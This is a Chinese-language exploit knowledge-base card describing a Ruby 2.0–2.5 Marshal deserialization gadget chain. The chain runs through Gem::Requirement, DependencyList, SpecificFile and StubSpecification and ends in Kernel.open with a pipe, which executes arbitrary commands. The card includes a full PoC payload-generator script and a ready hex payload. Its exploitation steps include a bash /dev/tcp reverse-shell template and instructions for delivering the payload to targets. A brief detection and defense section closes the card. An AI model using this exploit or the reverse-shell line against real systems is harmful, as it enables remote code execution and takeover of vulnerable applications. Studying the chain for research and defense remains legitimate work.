---
id: web-generic-ruby-marshal-gem-requirement-stubspecificfile-kernel-open-rce
title: Ruby 2.x 仅依赖标准库与 RubyGems 的通用 Marshal 反序列化 gadget chain：Marshal.load 自动调用 Gem::Requirement#marshal_load → each → @specs.sort → Gem::Source::SpecificFile#<=> → Gem::StubSpecification#name → Kernel.open("|命令") 执行任意命令
type: scenario
domain: web
path: web/generic
technique: ruby-marshal-stdlib-gem-requirement-kernel-open-pipe-rce
tags:
- web
- ruby
- deserialization
- marshal
- gadget
- rubygems
- kernel-open
- command-execution
- rce
- stdlib
affected_versions: Ruby 2.0 - 2.5（原文：据测试，版本 2.0 到 2.5 受到影响）
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1400
  verified_at: '2026-12-20T01:14:03+08:00'
  notes: 已对照原文逐环核对 Gem::Requirement#marshal_load → @requirements.each → Gem::DependencyList#each(@specs.sort) → Gem::Source::SpecificFile#<=> → Gem::StubSpecification#name/data → Kernel.open(loaded_from|命令)，含 Tracer 验证与 docker ruby:2.0-2.5 复现输出，一致；affected_versions 2.0-2.5 为原文明确表述，保留；SimpleDelegator 死循环链已排除为 DoS；未实测复现。
url: /docs/web/generic/web-generic-ruby-marshal-gem-requirement-stubspecificfile-kernel-open-rce/
draft: false
kb_aliases:
- Ruby 2.x 通用 Marshal 反序列化链
- Gem::Requirement marshal_load
- Gem::DependencyList each sort
- Gem::Source::SpecificFile <=>
- Gem::StubSpecification name open
- Kernel.open 管道命令执行
- Ruby 标准库 gadget chain
- Marshal.load 自动触发 RCE
- Gem::Requirement#marshal_load
- Kernel#open |命令
---

## 一句话结论

Ruby 2.x 应用对不可信数据调用 `Marshal.load` 时，无需 ActiveSupport/ERB 等外部依赖、也不需要反序列化后再调用任何方法，仅用标准库自带的 RubyGems 类即可构造通用 gadget chain 执行任意命令：`Gem::Requirement#marshal_load` 在反序列化时被自动调用 → `fix_syck_default_key_in_requirements` 对 `@requirements` 调 `each` → `Gem::DependencyList#each` 对 `@specs` 调 `sort` → `Array#sort` 对元素调 `<=>` 落到 `Gem::Source::SpecificFile#<=>` → `@spec.name` → `Gem::StubSpecification#name` → `data` → `Kernel.open(loaded_from, ...)`；把 `@loaded_from` 设为 `"|命令"` 即以管道方式执行系统命令（原文在 Ruby 2.0–2.5 上验证执行 `id`）。

## 原理

- **入口：Marshal.load 会自动调用 marshal_load**：Ruby 文档写明，若一个类定义了实例方法 `marshal_load`，那么该类对象在反序列化时该方法会被自动调用。因此存在「反序列化期间就自动触发」的初始 gadget——不需要应用在反序列化后再对该对象调用方法，也不给反序列化后的防御代码留检查机会。
- **初始 gadget：Gem::Requirement#marshal_load 提供任意对象的 each 调用**：

  ```ruby
  class Gem::Requirement
    # 1) we have complete control over array
    def marshal_load(array)
      # 2) so we can set @requirements to an object of our choosing
      @requirements = array[0]
      fix_syck_default_key_in_requirements
    end

    # 3) this method is invoked by marshal_load
    def fix_syck_default_key_in_requirements
      Gem.load_yaml
      # 4) we can call .each on any object
      @requirements.each do |r|
        if r[0].kind_of? Gem::SyckDefaultKey
          r[0] = "="
        end
      end
    end
  end
  ```

  `marshal_load` 的 `array` 完全由 payload 控制，把 `array[0]` 设成任意对象，就会对这个对象调用 `each`。
- **第二 gadget：Gem::DependencyList#each 把 each 变成「对任意对象数组 sort」**：`Gem::DependencyList`（mixin Tsort）的 `each` 实现里对 `@specs` 执行 `@specs.sort.reverse`。原文用 Ruby 自带 Tracer 验证：`ruby -rtracer -e 'dl=Gem::DependencyList.new; dl.instance_variable_set(:@specs,[nil,nil]); dl.each{}'` 输出 `dependency_list.rb:218: Gem::DependencyList:-: specs = @specs.sort.reverse`。于是可对任意对象数组调用 `sort`，即对元素调用 `<=>`。
- **第三 gadget：Gem::Source::SpecificFile#<=> 转成 @spec.name 调用**：

  ```ruby
  class Gem::Source::SpecificFile < Gem::Source
    def <=> other
      case other
      when Gem::Source::SpecificFile then
        return nil if @spec.name != other.spec.name   # [1]
        @spec.version <=> other.spec.version
      else
        super
      end
    end
  end
  ```

  令 `@specs` 两个元素都是 `Gem::Source::SpecificFile`（一个是设了 `@spec` 的实例，另一个空实例），sort 时就会对任意对象调用 `name`。
- **第四 gadget：Gem::StubSpecification#name → data → Kernel.open(loaded_from)**：

  ```ruby
  class Gem::StubSpecification < Gem::BasicSpecification   # BasicSpecification 有 attr_accessor :loaded_from
    def name
      data.name
    end
    private def data
      unless @data
        saved_lineno = $.
        # TODO It should be use `File.open`, but bundler-1.16.1 example expects Kernel#open.
        open loaded_from, OPEN_MODE do |file|
          ...
        end
      end
    end
  end
  ```

  `data` 里调用的 `open` 实际是 `Kernel#open`（原文点的 TODO 注释说本应 `File.open`，但 bundler-1.16.1 的例子期望 Kernel#open）。`@loaded_from` 由反序列化实例变量控制；而 `Kernel#open` 的第一参数首字符是管道符 `|` 时会执行其后的系统命令——`@loaded_from = "|id 1>&2"` 即命令执行。
- **为什么不需要「反序列化后再调用方法」**：整个链在 `Marshal.load` 恢复 `Gem::Requirement` 对象、调用其 `marshal_load` 时就依次走完（each → sort → <=> → name → data → open）。原文强调这避开了早前公开的链（Phrack 论文中由 Charlie Somerville 发现、joernchen 描述的链）的全部前提：必须已安装并加载 ActiveSupport gem、ERB 必须已加载、反序列化后必须对对象调用不存在的方法（method_missing）——那些前提在 Rails 应用几乎必然满足，但在其他 Ruby 应用中很少满足。
- **为什么只靠标准库**：要无依赖，gadget 只能取自标准库，且不是所有标准库都默认加载（Ruby 2.5.3 默认只加载 358 个类，其中 196 个没有定义自己的实例方法）。作者通过「调用 gadget 时顺带 require 其他库」扩大可用类池（例如 `Gem.deflate` 会 `require 'zlib'`，`require` 即使写在 module 内也会影响全局命名空间；rubygems 大量 `autoload`，payload 中访问这些常量会自动加载对应文件；`SortedSet.setup` 甚至 `require 'rbtree'`），最终从 RubyGems 选中上述四段组成的链。
- **受影响的版本**：原文在 docker `ruby:2.0`–`2.5` 上逐个验证成功执行 `id`，并称「据测试，版本 2.0 到 2.5 受到影响」「可以在 Ruby 2.0 到 2.5 版本中实现命令执行」；Ruby 1.8/1.9、`--disable-all` 启动、JRuby/Rubinius 列为未来工作。

## 触发条件

- 目标 Ruby 应用对攻击者可控的数据调用 `Marshal.load`（cookie、GET/POST 参数、缓存、会话字段等）；
- 目标 Ruby 版本在 2.0–2.5（原文测试范围）；标准库中的 RubyGems 类可用；
- 不需要 ActiveSupport/ERB 已加载，也不需要反序列化后对该对象做任何方法调用（与 ActiveSupport 代理链不同）；
- 攻击者能产出 Marshal payload：在本地 Ruby 跑生成脚本，或拿文中的 hex/Base64 payload 改命令后重新编码；
- 命令以反序列化进程的权限执行。

## 利用步骤

1. 在 Ruby 环境构造链（见 PoC 生成脚本）：先造 `Gem::StubSpecification` 实例并设 `@loaded_from = "|命令"`（如 `"|id 1>&2"`；反弹 shell 则写 `"|bash -i >& /dev/tcp/<ip>/<port> 0>&1"` 形式的管道命令）。
2. 造 `Gem::Source::SpecificFile` 实例并设 `@spec = stub_specification`；再建一个空的 `Gem::Source::SpecificFile` 作为「other」。可先 `specific_file <=> other_specific_file` 验证会走到 `@spec.name`。
3. 新建 `Gem::DependencyList` 并设 `@specs = [specific_file, other_specific_file]`；可先 `each{}` 验证会走 `@specs.sort`。
4. 给 `Gem::Requirement` 定义 `marshal_dump` 返回 `[$dependency_list]`，然后 `payload = Marshal.dump(Gem::Requirement.new)`。
5. 验证：`Marshal.load(payload)`（或新起 `ruby -e 'Marshal.load(STDIN.read) rescue nil'`）即执行命令；原文 docker 循环 6 个版本均打印 `uid=0(root) gid=0(root) groups=0(root)`。
6. 输出 `payload.unpack('H*')[0]`（hex）或 `Base64.encode64(payload)` 投递到目标的 `Marshal.load` 入口。

## PoC

```ruby
#!/usr/bin/env ruby

class Gem::StubSpecification
  def initialize; end
end

stub_specification = Gem::StubSpecification.new
stub_specification.instance_variable_set(:@loaded_from, "|id 1>&2")

puts "STEP n"
stub_specification.name rescue nil
puts

class Gem::Source::SpecificFile
  def initialize; end
end

specific_file = Gem::Source::SpecificFile.new
specific_file.instance_variable_set(:@spec, stub_specification)

other_specific_file = Gem::Source::SpecificFile.new

puts "STEP n-1"
specific_file <=> other_specific_file rescue nil
puts

$dependency_list = Gem::DependencyList.new
$dependency_list.instance_variable_set(:@specs, [specific_file, other_specific_file])

puts "STEP n-2"
$dependency_list.each{} rescue nil
puts

class Gem::Requirement
  def marshal_dump
    [$dependency_list]
  end
end

payload = Marshal.dump(Gem::Requirement.new)

puts "STEP n-3"
Marshal.load(payload) rescue nil
puts

puts "VALIDATION (in fresh ruby process):"
IO.popen("ruby -e 'Marshal.load(STDIN.read) rescue nil'", "r+") do |pipe|
  pipe.print payload
  pipe.close_write
  puts pipe.gets
  puts
end

puts "Payload (hex):"
puts payload.unpack('H*')[0]
puts

require "base64"
puts "Payload (Base64 encoded):"
puts Base64.encode64(payload)
```

```text
# 原文验证用的 hex payload（命令为 |id 1>&2；Ruby 2.0-2.5 的 docker 均输出 uid=0(root)）
ruby -e 'Marshal.load(["0408553a1547656d3a3a526571756972656d656e745b066f3a1847656d3a3a446570656e64656e63794c697374073a0b4073706563735b076f3a1e47656d3a3a536f757263653a3a537065636966696346696c65063a0a40737065636f3a1b47656d3a3a5374756253706563696669636174696f6e083a11406c6f616465645f66726f6d49220d7c696420313e2632063a0645543a0a4064617461303b09306f3b08003a1140646576656c6f706d656e7446"].pack("H*")) rescue nil'
```

## 变体与关联

- [[web-generic-ruby-marshal-deprecatedinstancevariableproxy-erb-erubis-eval-rce]]：ActiveSupport 版 Ruby Marshal 通用链（`DeprecatedInstanceVariableProxy` → `ERB/Erubis #result` → `eval(@src)`），需 ActiveSupport 已加载、且反序列化后要对该对象调用方法由 `method_missing` 转发；本卡是只用标准库/RubyGems、由 `marshal_load` 在反序列化时自动触发的另一条通用链，sink 是 `Kernel.open` 管道而非 `eval`。两者互补。
- [[web-generic-rce-ghes-rack-session-cookie-default-secret-marshal-deserialization]]、[[web-generic-rce-rails-activestorage-cve-2019-5420-marshal-messageverifier-deserialization]]、[[web-generic-rce-ghes-cve-2024-0200-unsafe-reflection-marshal-cookie-rce]]：具体的 `Marshal.load` 入口/签名伪造场景，可选本条或 ActiveSupport 代理链作 gadget；本条不需要任何 gem 依赖，适用面更广。
- 原文提及的其它候选 gadget（未组成完整利用链，仅作原语参考）：`Gem::Source::Git#cache` 里 `system @git, 'clone', '--quiet', '--bare', '--no-hardlinks', @repository, repo_cache_dir`——结合一个能调用 `cache` 方法的 gadget 即可 RCE（原文未给出该调用方）；`Gem::Security::Policy` 的 `alias to_s name`（可让 `to_s` 返回任意对象）；`IPAddr#to_i` 直接 `return @addr`（让 `to_i` 返回任意对象）。
- 挖链时可用的「扩大类池」手法（原文研究过程，非独立利用）：`Gem.deflate` 的 `require 'zlib'` 会把库加载进全局命名空间；rubygems 里大量 `autoload` 常量会在 payload 引用时加载对应文件；`SortedSet.setup` 的 `require 'rbtree'` 会沿 load path 搜索（strace 可见 `/usr/local/lib/site_ruby/.../rbtree.rb` 等探测）；`Digest.const_missing` 可经 `const_get` 调到但字符集校验挡住目录穿越；`Gem::CommandManager#[]` 的 `require "rubygems/commands/#{command_name}_command"` 因后缀无法截断、未利用。
- 排除：`SimpleDelegator#marshal_dump` 返回自引用的 `Gem::List` 链会在反序列化时无限循环（原文称「进入一个无限循环」）——属 DoS，不在本卡范围。
- 基础：`Marshal.dump`/`Marshal.load`（Ruby 的 marshalling）格式与 `marshal_load` 钩子；Ruby「一切皆对象」让对方每步都能把调用转成任意对象上的通用方法（each → sort → <=> → name → data → open）。

## 检测与防御

- 入口审计：Ruby 应用把不可信输入（cookie/请求参数/缓存/会话）交给 `Marshal.load` 是根本风险；应改用 JSON 等安全格式，必须反序列化时加 HMAC 签名且 secret 不可预测。
- 检测：Ruby 进程处理的 Marshal 数据中出现 `Gem::Requirement`、`Gem::DependencyList`、`Gem::Source::SpecificFile`、`Gem::StubSpecification` 等类名与 `@loaded_from`；进程随后出现以 `|` 开头的 open 调用/子 shell 进程（Kernel#open 管道等价 fork shell）；可 hook/审计 `Kernel#open` 收到以 `|` 开头的参数（Ruby 应用层或 RASP 均可）。
- 防御：绝不对不可信数据调用 `Marshal.load`；应用进程最小权限运行；升级/评估 Ruby 版本（本链原文测试 2.0–2.5；1.8/1.9 与 2.6+ 未在该原文评估）；对反序列化调用点做代码审计与白名单。
